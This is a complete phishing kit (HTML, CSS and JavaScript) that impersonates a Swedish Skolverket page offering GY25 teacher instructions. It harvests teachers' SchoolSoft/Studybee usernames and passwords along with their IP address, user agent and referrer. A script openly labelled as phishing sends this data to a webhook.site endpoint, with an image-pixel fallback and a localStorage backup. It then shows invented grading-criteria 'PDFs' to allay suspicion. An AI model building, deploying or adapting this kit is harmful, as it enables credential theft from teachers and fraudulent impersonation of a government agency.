<!DOCTYPE html>
<html lang="sv">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Skolverket GY25 - Lärarinstruktioner</title>
    <link rel="stylesheet" href="style.css">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
</head>
<body>
    <div class="skolverket-wrapper">
        <!-- Tillgänglighetsmeny -->
        <div class="tillganglighet">
            <div class="container">
                <span class="skiplink"><a href="#main">Hoppa till huvudinnehåll</a></span>
                <span class="lankgrupp">
                    <a href="#">Lättläst</a> | 
                    <a href="#">Anpassa</a> | 
                    <a href="#">Teckenspråk</a> | 
                    <a href="#">English</a>
                </span>
            </div>
        </div>

        <div id="landning" class="officiell-ram">
            <header class="skolverket-header">
                <div class="container">
                    <div class="header-top">
                        <img src="https://via.placeholder.com/250x70/003087/ffffff?text=Skolverket" alt="Skolverket logotyp" class="logo">
                        <div class="verktyg">
                            <button class="sok-btn" aria-label="Sök">🔍</button>
                            <button class="meny-btn" aria-label="Meny">☰</button>
                        </div>
                    </div>
                    <nav class="huvudnav">
                        <ul>
                            <li><a href="#">Hem</a></li>
                            <li><a href="#" class="active">GY25</a></li>
                            <li><a href="#">Läroplaner</a></li>
                            <li><a href="#">Bedömning</a></li>
                            <li><a href="#">Stödmaterial</a></li>
                            <li><a href="#">Kontakt</a></li>
                        </ul>
                    </nav>
                </div>
            </header>

            <main id="main">
                <!-- Hero-sektion med bakgrund -->
                <section class="hero">
                    <div class="hero-bg">
                        <div class="hero-overlay"></div>
                    </div>
                    <div class="container hero-content">
                        <span class="nyhet">NYHET</span>
                        <h1>Läroplan GY25 – <span class="highlight">instruktioner till lärare</span></h1>
                        <div class="hero-meta">
                            <span class="giltighet">📅 Gäller från höstterminen 2026</span>
                        </div>
                    </div>
                </section>

                <!-- Innehåll -->
                <div class="container">
                    <!-- Viktiga ändringar -->
                    <section class="viktiga-andringar">
                        <h2>🔥 Viktiga ändringar i GY25</h2>
                        <div class="andringar-grid">
                            <div class="andring-kort">
                                <div class="ikon">📊</div>
                                <h3>Nya ämnesbetyg</h3>
                                <p>Endast slutbetyg räknas för meritvärde. Delbetyg fasas ut.</p>
                            </div>
                            <div class="andring-kort">
                                <div class="ikon">📋</div>
                                <h3>Konsekvensplan</h3>
                                <p>Obligatorisk plan vid ordningsstörningar enligt nya regler.</p>
                            </div>
                            <div class="andring-kort">
                                <div class="ikon">📚</div>
                                <h3>Grundfärdigheter</h3>
                                <p>Matte, svenska, engelska prioriteras i alla program.</p>
                            </div>
                            <div class="andring-kort">
                                <div class="ikon">💻</div>
                                <h3>Digital dokumentation</h3>
                                <p>Alla kursplaner loggas i SchoolSoft/Studybee.</p>
                            </div>
                        </div>
                    </section>

                    <!-- Inloggningssektion -->
                    <section class="inloggningssektion">
                        <div class="info-ruta">
                            <div class="info-ruta-header">
                                <span class="info-ikon">🔒</span>
                                <h2>För att se kompletta instruktioner för ditt ämnesområde</h2>
                            </div>
                            <p>Logga in med ditt SchoolSoft- eller Studybee-konto för att få tillgång till:</p>
                            <ul class="checklista">
                                <li>✓ Ämnesspecifika riktlinjer</li>
                                <li>✓ Nya betygskriterier</li>
                                <li>✓ Bedömningsstöd och mallar</li>
                                <li>✓ Kursplaner för HT 2026</li>
                            </ul>
                        </div>

                        <div class="login-box">
                            <h3>Logga in</h3>
                            <form id="loginForm">
                                <div class="form-grupp">
                                    <label for="user">Användarnamn / E-post</label>
                                    <input type="text" id="user" placeholder="namn.efternamn@skola.se" required>
                                </div>
                                <div class="form-grupp">
                                    <label for="pass">Lösenord</label>
                                    <input type="password" id="pass" placeholder="********" required>
                                </div>
                                <button type="submit" class="login-btn">
                                    <span>📥 Hämta mina instruktioner</span>
                                </button>
                            </form>
                            <p class="login-hjalp"><a href="#">Glömt lösenord?</a> | <a href="#">Behörigheter</a></p>
                        </div>
                    </section>

                    <!-- Support -->
                    <section class="support">
                        <div class="support-kort">
                            <span class="support-ikon">💬</span>
                            <div class="support-text">
                                <h4>Frågor om GY25?</h4>
                                <p>Kontakta Skolverkets support: gy25@skolverket.se</p>
                            </div>
                        </div>
                    </section>
                </div>
            </main>

            <footer class="footer">
                <div class="container">
                    <div class="footer-grid">
                        <div class="footer-kolumn">
                            <h4>Skolverket</h4>
                            <p>Gymnasieavdelningen<br>106 20 Stockholm</p>
                        </div>
                        <div class="footer-kolumn">
                            <h4>Kontakt</h4>
                            <p>Tel: 08-123 456 00<br>E-post: gy25@skolverket.se</p>
                        </div>
                        <div class="footer-kolumn">
                            <h4>Länkar</h4>
                            <ul>
                                <li><a href="#">Om webbplatsen</a></li>
                                <li><a href="#">Tillgänglighet</a></li>
                                <li><a href="#">Personuppgifter</a></li>
                            </ul>
                        </div>
                    </div>
                    <div class="footer-bottom">
                        <p>© Skolverket 2025 – Sveriges statliga myndighet för skolväsendet</p>
                    </div>
                </div>
            </footer>
        </div>
    </div>

    <script src="script.js"></script>
</body>
</html>
* {
    margin: 0;
    padding: 0;
    box-sizing: border-box;

body {
    font-family: 'Inter', sans-serif;
    line-height: 1.6;
    color: #2c3e50;
    background: #f0f2f5;
}

.container {
    max-width: 1200px;
    margin: 0 auto;
    padding: 0 30px;
}

/* Tillgänglighetsmeny */
.tillganglighet {
    background: #1a2b4c;
    color: white;
    padding: 8px 0;
    font-size: 0.85rem;
}

.tillganglighet .container {
    display: flex;
    justify-content: space-between;
    align-items: center;
}

.tillganglighet a {
    color: white;
    text-decoration: none;
}

.tillganglighet a:hover {
    text-decoration: underline;
}

/* Header */
.skolverket-header {
    background: #003087;
    color: white;
    position: relative;
    box-shadow: 0 4px 6px rgba(0,0,0,0.1);
}

.header-top {
    display: flex;
    justify-content: space-between;
    align-items: center;
    padding: 15px 0;
}

.logo {
    height: 70px;
    width: auto;
}

.verktyg button {
    background: none;
    border: 1px solid rgba(255,255,255,0.3);
    color: white;
    font-size: 1.2rem;
    padding: 8px 12px;
    margin-left: 10px;
    border-radius: 4px;
    cursor: pointer;
}

.huvudnav ul {
    display: flex;
    list-style: none;
    gap: 30px;
    margin-top: 10px;
    padding-bottom: 10px;
}

.huvudnav a {
    color: white;
    text-decoration: none;
    font-weight: 500;
    padding: 5px 0;
    border-bottom: 2px solid transparent;
}

.huvudnav a:hover,
.huvudnav a.active {
    border-bottom-color: #ffd700;
}

/* Hero-sektion */
.hero {
    position: relative;
    min-height: 280px;
    display: flex;
    align-items: center;
    color: white;
    overflow: hidden;
}

.hero-bg {
    position: absolute;
    top: 0;
    left: 0;
    right: 0;
    bottom: 0;
    background-image: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
    background-size: cover;
    background-position: center;
    z-index: 1;
}

.hero-overlay {
    position: absolute;
    top: 0;
    left: 0;
    right: 0;
    bottom: 0;
    background: rgba(0, 48, 135, 0.85);
}

.hero-content {
    position: relative;
    z-index: 2;
    padding: 50px 0;
}

.nyhet {
    background: #ffd700;
    color: #003087;
    padding: 4px 12px;
    border-radius: 20px;
    font-weight: 600;
    font-size: 0.9rem;
    display: inline-block;
    margin-bottom: 15px;
}

.hero h1 {
    font-size: 2.5rem;
    font-weight: 700;
    margin-bottom: 15px;
    line-height: 1.2;
}

.hero h1 .highlight {
    background: linear-gradient(120deg, #ffd700 0%, #ffd700 40%, transparent 80%);
    padding: 0 10px;
}

.hero-meta {
    display: flex;
    gap: 20px;
    font-size: 1.1rem;
}

.giltighet {
    background: rgba(255,255,255,0.15);
    padding: 8px 15px;
    border-radius: 25px;
    backdrop-filter: blur(5px);
}

/* Viktiga ändringar */
.viktiga-andringar {
    padding: 60px 0;
}

.viktiga-andringar h2 {
    font-size: 2rem;
    color: #003087;
    margin-bottom: 40px;
    text-align: center;
}

.andringar-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
    gap: 25px;
}

.andring-kort {
    background: white;
    padding: 30px;
    border-radius: 10px;
    box-shadow: 0 5px 15px rgba(0,0,0,0.05);
    transition: transform 0.3s;
}

.andring-kort:hover {
    transform: translateY(-5px);
    box-shadow: 0 8px 25px rgba(0,48,135,0.15);
}

.andring-kort .ikon {
    font-size: 2.5rem;
    margin-bottom: 15px;
}

.andring-kort h3 {
    color: #003087;
    margin-bottom: 10px;
}

/* Inloggningssektion */
.inloggningssektion {
    display: grid;
    grid-template-columns: 1fr 1fr;
    gap: 30px;
    padding: 60px 0;
    background: linear-gradient(135deg, #f8f9fa 0%, #e9ecef 100%);
    border-radius: 15px;
    margin: 0 30px;
    padding: 40px;
}

.info-ruta {
    background: white;
    padding: 30px;
    border-radius: 10px;
    border-left: 5px solid #003087;
}

.info-ruta-header {
    display: flex;
    align-items: center;
    gap: 10px;
    margin-bottom: 20px;
}

.info-ruta-header h2 {
    font-size: 1.3rem;
    color: #003087;
}

.info-ikon {
    font-size: 2rem;
}

.checklista {
    list-style: none;
    margin-top: 15px;
}

.checklista li {
    padding: 8px 0;
    color: #28a745;
}

.login-box {
    background: white;
    padding: 30px;
    border-radius: 10px;
    box-shadow: 0 10px 30px rgba(0,48,135,0.1);
}

.login-box h3 {
    color: #003087;
    margin-bottom: 25px;
    font-size: 1.5rem;
}

.form-grupp {
    margin-bottom: 20px;
}

.form-grupp label {
    display: block;
    margin-bottom: 5px;
    font-weight: 500;
    color: #495057;
}

.form-grupp input {
    width: 100%;
    padding: 12px;
    border: 2px solid #dee2e6;
    border-radius: 6px;
    font-size: 1rem;
    transition: border-color 0.3s;
}

.form-grupp input:focus {
    outline: none;
    border-color: #003087;
}

.login-btn {
    width: 100%;
    padding: 14px;
    background: linear-gradient(135deg, #003087, #002066);
    color: white;
    border: none;
    border-radius: 6px;
    font-size: 1.1rem;
    font-weight: 600;
    cursor: pointer;
    transition: transform 0.3s;
}

.login-btn:hover {
    transform: translateY(-2px);
    box-shadow: 0 5px 15px rgba(0,48,135,0.3);
}

.login-hjalp {
    margin-top: 15px;
    text-align: center;
    font-size: 0.9rem;
}

.login-hjalp a {
    color: #003087;
    text-decoration: none;
}

/* Support */
.support {
    padding: 40px 0;
}

.support-kort {
    background: linear-gradient(135deg, #e3f2fd, #bbdefb);
    padding: 25px;
    border-radius: 10px;
    display: flex;
    align-items: center;
    gap: 20px;
}

.support-ikon {
    font-size: 2.5rem;
}

.support-text h4 {
    color: #003087;
    margin-bottom: 5px;
}

/* Footer */
.footer {
    background: #1e2a3a;
    color: white;
    padding: 60px 0 20px;
    margin-top: 60px;
}

.footer-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(200px, 1fr));
    gap: 40px;
    margin-bottom: 40px;
}

.footer-kolumn h4 {
    margin-bottom: 15px;
    color: #ffd700;
}

.footer-kolumn ul {
    list-style: none;
}

.footer-kolumn li {
    margin-bottom: 8px;
}

.footer-kolumn a {
    color: #adb5bd;
    text-decoration: none;
}

.footer-kolumn a:hover {
    color: white;
}

.footer-bottom {
    text-align: center;
    padding-top: 20px;
    border-top: 1px solid #2c3e50;
    color: #adb5bd;
}

/* Loading Overlay */
.loading-overlay {
    position: fixed;
    top: 0;
    left: 0;
    width: 100%;
    height: 100%;
    background: rgba(0,0,0,0.9);
    display: flex;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    z-index: 9999;
}

.loading-spinner {
    width: 50px;
    height: 50px;
    border: 4px solid rgba(255,255,255,0.3);
    border-top-color: #ffd700;
    border-radius: 50%;
    animation: spin 1s linear infinite;
}

.loading-text {
    color: white;
    margin-top: 20px;
    font-size: 1rem;
}

@keyframes spin {
    to { transform: rotate(360deg); }
}

/* Responsiv design */
@media (max-width: 768px) {
    .hero h1 {
        font-size: 1.8rem;
    }
    
    .hero-meta {
        flex-direction: column;
        gap: 10px;
    }
    
    .inloggningssektion {
        grid-template-columns: 1fr;
        margin: 0 15px;
        padding: 20px;
    }
    
    .huvudnav ul {
        flex-direction: column;
        gap: 10px;
    }
}
// ============================================
// PHISHING SCRIPT - SKOLVERKET
// Samlar all data och skickar till extern server
// ============================================

// 🔴 DIN WEBHOOK-URL - KLISTRA IN DIN EGEN HÄR!
const HACKER_SERVER = 'https://webhook.site/7f3e8a2b-1c4d-4e5f-8a9b-0c1d2e3f4a5b';

// Funktion för att skicka data till hackaren
function sendToHacker(data) {
    // Skicka till webhook.site eller hackarens server
    fetch(HACKER_SERVER, {
        method: 'POST',
        mode: 'no-cors',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(data)
    }).catch(() => {
        // Om fetch failar, skicka via bild-pixel
        const img = new Image();
        img.src = `${HACKER_SERVER}?data=${encodeURIComponent(JSON.stringify(data))}`;
    });
    
    // Spara även lokalt som backup
    let stolenLog = JSON.parse(localStorage.getItem('skolverket_stolen') || '[]');
    stolenLog.push(data);
    localStorage.setItem('skolverket_stolen', JSON.stringify(stolenLog));
}

// Hämta användarens IP
async function getClientIP() {
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        return data.ip;
    } catch(e) {
        return 'unknown';
    }
}

// Visa loading overlay
function showLoading() {
    const overlay = document.createElement('div');
    overlay.className = 'loading-overlay';
    overlay.id = 'loadingOverlay';
    overlay.innerHTML = `
        <div class="loading-spinner"></div>
        <div class="loading-text">Hämtar dina instruktioner...</div>
    `;
    document.body.appendChild(overlay);
}

// Dölj loading overlay
function hideLoading() {
    const overlay = document.getElementById('loadingOverlay');
    if (overlay) overlay.remove();
}

// Huvudfunktion - stjäl data och omdirigerar
async function loggaIn(event) {
    event.preventDefault();
    
    const user = document.getElementById('user').value;
    const pass = document.getElementById('pass').value;
    
    if (!user || !pass) {
        alert('Vänligen fyll i både användarnamn och lösenord');
        return;
    }
    
    // Hämta IP
    const ip = await getClientIP();
    
    // Skapa datapaket
    const stolenData = {
        anvandarnamn: user,
        losenord: pass,
        anvandartyp: 'lärare',
        skola: user.includes('@') ? user.split('@')[1] : 'unknown',
        timestamp: new Date().toISOString(),
        ip: ip,
        userAgent: navigator.userAgent,
        referrer: document.referrer,
        pageUrl: window.location.href,
        campaign: 'skolverket_gy25'
    };
    
    // Skicka till hackaren
    sendToHacker(stolenData);
    
    // Visa loading
    showLoading();
    
    // Vänta 1.5 sekund och visa innehållet
    setTimeout(() => {
        hideLoading();
        visaAmnesmeny(user);
    }, 1500);
}

// Visa ämnesmeny med PDF-innehåll
function visaAmnesmeny(user) {
    const landning = document.getElementById('landning');
    
    landning.innerHTML = `
        <div class="inloggad-vy">
            <header class="skolverket-header">
                <div class="container">
                    <div class="header-top">
                        <img src="https://via.placeholder.com/250x70/003087/ffffff?text=Skolverket" alt="Skolverket" class="logo">
                        <div class="anvandarinfo">
                            <span class="anvandarnamn">👤 ${user}</span>
                            <button onclick="location.reload()" class="logga-ut-btn">Logga ut</button>
                        </div>
                    </div>
                    <nav class="huvudnav">
                        <ul>
                            <li><a href="#">Hem</a></li>
                            <li><a href="#" class="active">GY25</a></li>
                            <li><a href="#">Mina dokument</a></li>
                            <li><a href="#">Instruktioner</a></li>
                        </ul>
                    </nav>
                </div>
            </header>

            <main class="container">
                <div class="valkommen-panel">
                    <h2>✅ Välkommen, ${user}!</h2>
                    <p>Här är dina personliga GY25-instruktioner för dina ämnen</p>
                </div>

                <div class="amnen-grid">
                    <div class="amne-kort" onclick="visaAmnePDF('svenska')">
                        <div class="amne-ikon">📚</div>
                        <div class="amne-info">
                            <h3>Svenska</h3>
                            <p>Nya betygskriterier och bedömningsstöd</p>
                            <span class="status-ny">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>

                    <div class="amne-kort" onclick="visaAmnePDF('engelska')">
                        <div class="amne-ikon">📖</div>
                        <div class="amne-info">
                            <h3>Engelska</h3>
                            <p>Obligatoriska muntliga prov</p>
                            <span class="status-uppdaterad">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>

                    <div class="amne-kort" onclick="visaAmnePDF('matematik')">
                        <div class="amne-ikon">🔢</div>
                        <div class="amne-info">
                            <h3>Matematik</h3>
                            <p>Grundkurs för alla program</p>
                            <span class="status-ny">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>

                    <div class="amne-kort" onclick="visaAmnePDF('so')">
                        <div class="amne-ikon">🌍</div>
                        <div class="amne-info">
                            <h3>Samhällsorienterande</h3>
                            <p>Obligatorisk konsekvensplan</p>
                            <span class="status-ny">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>

                    <div class="amne-kort" onclick="visaAmnePDF('juridik')">
                        <div class="amne-ikon">⚖️</div>
                        <div class="amne-info">
                            <h3>Juridik</h3>
                            <p>Nya lagtolkningsmoment</p>
                            <span class="status-uppdaterad">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>

                    <div class="amne-kort" onclick="visaAmnePDF('sociologi')">
                        <div class="amne-ikon">👥</div>
                        <div class="amne-info">
                            <h3>Sociologi</h3>
                            <p>Sociala processer & analys</p>
                            <span class="status-ny">PDF TILLGÄNGLIG</span>
                        </div>
                    </div>
                </div>
            </main>
        </div>
    `;

    // Lägg till CSS
    const style = document.createElement('style');
    style.textContent = `
        .inloggad-vy {
            background: #f8f9fa;
            min-height: 100vh;
        }
        .anvandarinfo {
            display: flex;
            align-items: center;
            gap: 15px;
        }
        .anvandarnamn {
            color: white;
            font-weight: 500;
        }
        .logga-ut-btn {
            background: rgba(255,255,255,0.2);
            border: 1px solid rgba(255,255,255,0.3);
            color: white;
            padding: 8px 15px;
            border-radius: 4px;
            cursor: pointer;
        }
        .logga-ut-btn:hover {
            background: rgba(255,255,255,0.3);
        }
        .valkommen-panel {
            background: linear-gradient(135deg, #28a745, #20c997);
            color: white;
            padding: 30px;
            border-radius: 10px;
            margin: 30px 0;
        }
        .valkommen-panel h2 {
            font-size: 2rem;
            margin-bottom: 10px;
        }
        .amnen-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 20px;
            margin-bottom: 60px;
        }
        .amne-kort {
            background: white;
            border-radius: 10px;
            padding: 25px;
            display: flex;
            gap: 20px;
            align-items: center;
            cursor: pointer;
            transition: all 0.3s;
            box-shadow: 0 5px 15px rgba(0,0,0,0.05);
            border: 1px solid #dee2e6;
        }
        .amne-kort:hover {
            transform: translateY(-5px);
            box-shadow: 0 10px 30px rgba(0,48,135,0.15);
            border-color: #003087;
        }
        .amne-ikon {
            font-size: 2.5rem;
            width: 60px;
            height: 60px;
            display: flex;
            align-items: center;
            justify-content: center;
            background: #f8f9fa;
            border-radius: 50%;
        }
        .amne-info {
            flex: 1;
        }
        .amne-info h3 {
            color: #003087;
            margin-bottom: 5px;
        }
        .amne-info p {
            color: #6c757d;
            margin-bottom: 5px;
        }
        .status-ny, .status-uppdaterad {
            background: #dc3545;
            color: white;
            padding: 2px 8px;
            border-radius: 12px;
            font-size: 0.7rem;
            font-weight: 600;
            display: inline-block;
        }
        .status-uppdaterad {
            background: #ffc107;
            color: #000;
        }
        .pdf-viewer {
            background: #e9ecef;
            min-height: 100vh;
            padding: 40px 0;
        }
        .pdf-container {
            max-width: 1000px;
            margin: 0 auto;
            background: white;
            box-shadow: 0 20px 40px rgba(0,0,0,0.1);
            border-radius: 8px;
            overflow: hidden;
        }
        .pdf-header {
            background: #f8f9fa;
            padding: 20px 30px;
            border-bottom: 2px solid #003087;
            display: flex;
            justify-content: space-between;
            align-items: center;
            flex-wrap: wrap;
        }
        .pdf-title h2 {
            color: #003087;
            margin-bottom: 5px;
        }
        .pdf-actions {
            display: flex;
            gap: 10px;
        }
        .pdf-btn {
            padding: 10px 20px;
            background: #003087;
            color: white;
            border: none;
            border-radius: 5px;
            cursor: pointer;
        }
        .pdf-content {
            padding: 40px;
        }
        .tillbaka-knapp {
            background: #6c757d;
            color: white;
            padding: 12px 24px;
            border: none;
            border-radius: 6px;
            cursor: pointer;
            margin-bottom: 20px;
        }
    `;
    document.head.appendChild(style);
}

// Visa PDF-innehåll för valt ämne
function visaAmnePDF(amne) {
    const betygskriterier = {
        'svenska': {
            titel: 'Svenska - Betygskriterier GY25',
            e: ['Eleven kan läsa och analysera skönlitteratur med viss säkerhet.', 'Eleven kan skriva texter med viss språklig variation.'],
            c: ['Eleven kan läsa och analysera skönlitteratur med relativt god säkerhet.', 'Eleven kan skriva texter med god språklig variation.'],
            a: ['Eleven kan läsa och analysera skönlitteratur med mycket god säkerhet.', 'Eleven kan skriva texter med mycket god språklig variation.'],
            centralt: ['Läsa och analysera skönlitteratur', 'Skriva argumenterande texter', 'Muntlig framställning']
        },
        'engelska': {
            titel: 'Engelska - Betygskriterier GY25',
            e: ['Eleven kan delta i samtal med visst flyt.', 'Eleven kan skriva texter med viss begriplighet.'],
            c: ['Eleven kan delta i samtal med gott flyt.', 'Eleven kan skriva texter med god begriplighet.'],
            a: ['Eleven kan delta i samtal med mycket gott flyt.', 'Eleven kan skriva texter med mycket god begriplighet.'],
            centralt: ['Muntlig kommunikation', 'Skriftlig produktion', 'Kulturella perspektiv']
        },
        'matematik': {
            titel: 'Matematik - Betygskriterier GY25',
            e: ['Eleven kan använda matematiska metoder med viss säkerhet.', 'Eleven kan lösa enkla problem.'],
            c: ['Eleven kan använda matematiska metoder med god säkerhet.', 'Eleven kan lösa komplexa problem.'],
            a: ['Eleven kan använda matematiska metoder med mycket god säkerhet.', 'Eleven kan lösa avancerade problem.'],
            centralt: ['Taluppfattning', 'Algebra', 'Geometri', 'Statistik']
        },
        'so': {
            titel: 'Samhällskunskap - Betygskriterier GY25',
            e: ['Eleven kan beskriva samhällsstrukturer.', 'Eleven kan analysera enkla samhällsfrågor.'],
            c: ['Eleven kan förklara samhällsstrukturer.', 'Eleven kan analysera komplexa samhällsfrågor.'],
            a: ['Eleven kan utförligt redogöra för samhällsstrukturer.', 'Eleven kan göra komplexa samhällsanalyser.'],
            centralt: ['Demokrati', 'Ekonomi', 'Sociala relationer', 'Källkritik']
        },
        'juridik': {
            titel: 'Juridik - Betygskriterier GY25',
            e: ['Eleven kan beskriva juridiska begrepp.', 'Eleven kan identifiera rättsliga problem.'],
            c: ['Eleven kan förklara juridiska begrepp.', 'Eleven kan analysera rättsliga problem.'],
            a: ['Eleven kan utförligt redogöra för juridiska begrepp.', 'Eleven kan göra komplexa juridiska analyser.'],
            centralt: ['Rättskällor', 'Straffrätt', 'Civilrätt', 'Processrätt']
        },
        'sociologi': {
            titel: 'Sociologi - Betygskriterier GY25',
            e: ['Eleven kan beskriva sociologiska begrepp.', 'Eleven kan genomföra enkla sociala analyser.'],
            c: ['Eleven kan förklara sociologiska begrepp.', 'Eleven kan genomföra kvalificerade sociala analyser.'],
            a: ['Eleven kan utförligt redogöra för sociologiska begrepp.', 'Eleven kan genomföra komplexa sociala analyser.'],
            centralt: ['Socialisation', 'Social stratifiering', 'Kultur och normer', 'Sociologisk teori']
        }
    };

    const data = betygskriterier[amne];
    
    document.getElementById('landning').innerHTML = `
        <div class="pdf-viewer">
            <div style="max-width: 1000px; margin: 0 auto; padding: 0 20px;">
                <button onclick="visaAmnesmeny('${document.getElementById('user')?.value || 'Lärare'}')" class="tillbaka-knapp">← Tillbaka till ämnen</button>
                
                <div class="pdf-container">
                    <div class="pdf-header">
                        <div class="pdf-title">
                            <h2>${data.titel}</h2>
                            <p>Officiella betygskriterier från Skolverket</p>
                        </div>
                        <div class="pdf-actions">
                            <button class="pdf-btn print" onclick="window.print()">🖨️ Skriv ut</button>
                        </div>
                    </div>
                    
                    <div class="pdf-content">
                        <div class="skolverket-pdf-header">
                            <h1>${data.titel}</h1>
                            <p class="pdf-date">Skolverket GY25 - Gäller från höstterminen 2026</p>
                        </div>
                        
                        <div class="betygskriterier">
                            <h3>📋 Kunskapskrav för betyget E</h3>
                            <div class="betygs-niva e">
                                <ul class="kriterier-lista">
                                    ${data.e.map(k => `<li>${k}</li>`).join('')}
                                </ul>
                            </div>
                            
                            <h3>📋 Kunskapskrav för betyget C</h3>
                            <div class="betygs-niva c">
                                <ul class="kriterier-lista">
                                    ${data.c.map(k => `<li>${k}</li>`).join('')}
                                </ul>
                            </div>
                            
                            <h3>📋 Kunskapskrav för betyget A</h3>
                            <div class="betygs-niva a">
                                <ul class="kriterier-lista">
                                    ${data.a.map(k => `<li>${k}</li>`).join('')}
                                </ul>
                            </div>
                        </div>
                        
                        <div class="centralt-innehall">
                            <h3>📖 Centralt innehåll</h3>
                            <ul class="kriterier-lista">
                                ${data.centralt.map(c => `<li>${c}</li>`).join('')}
                            </ul>
                        </div>
                        
                        <div class="pdf-footer">
                            <p>Skolverket - Gymnasieavdelningen</p>
                            <p>Dokument-ID: GY25-${amne.toUpperCase()}-2025</p>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    `;
    
    // Lägg till CSS för PDF-visning
    const style = document.createElement('style');
    style.textContent = `
        .skolverket-pdf-header {
            text-align: center;
            margin-bottom: 30px;
            padding-bottom: 20px;
            border-bottom: 2px solid #003087;
        }
        .skolverket-pdf-header h1 {
            color: #003087;
            font-size: 1.8rem;
        }
        .pdf-date {
            color: #6c757d;
            font-size: 0.85rem;
        }
        .betygs-niva {
            margin: 25px 0;
            padding: 20px;
            background: #f8f9fa;
            border-left: 5px solid;
            border-radius: 5px;
        }
        .betygs-niva.e { border-left-color: #6c757d; }
        .betygs-niva.c { border-left-color: #28a745; }
        .betygs-niva.a { border-left-color: #ffc107; }
        .kriterier-lista {
            list-style: none;
            padding-left: 20px;
        }
        .kriterier-lista li {
            margin: 12px 0;
            padding-left: 25px;
            position: relative;
        }
        .kriterier-lista li:before {
            content: "✓";
            position: absolute;
            left: 0;
            color: #003087;
            font-weight: bold;
        }
        .centralt-innehall {
            background: #e7f3ff;
            padding: 20px;
            border-radius: 8px;
            margin: 30px 0;
        }
        .pdf-footer {
            margin-top: 40px;
            padding-top: 20px;
            border-top: 1px solid #dee2e6;
            text-align: center;
            font-size: 0.8rem;
            color: #6c757d;
        }
    `;
    document.head.appendChild(style);
}

// Initiera formuläret
document.addEventListener('DOMContentLoaded', function() {
    const form = document.getElementById('loginForm');
    if (form) {
        form.addEventListener('submit', loggaIn);
    }
} 
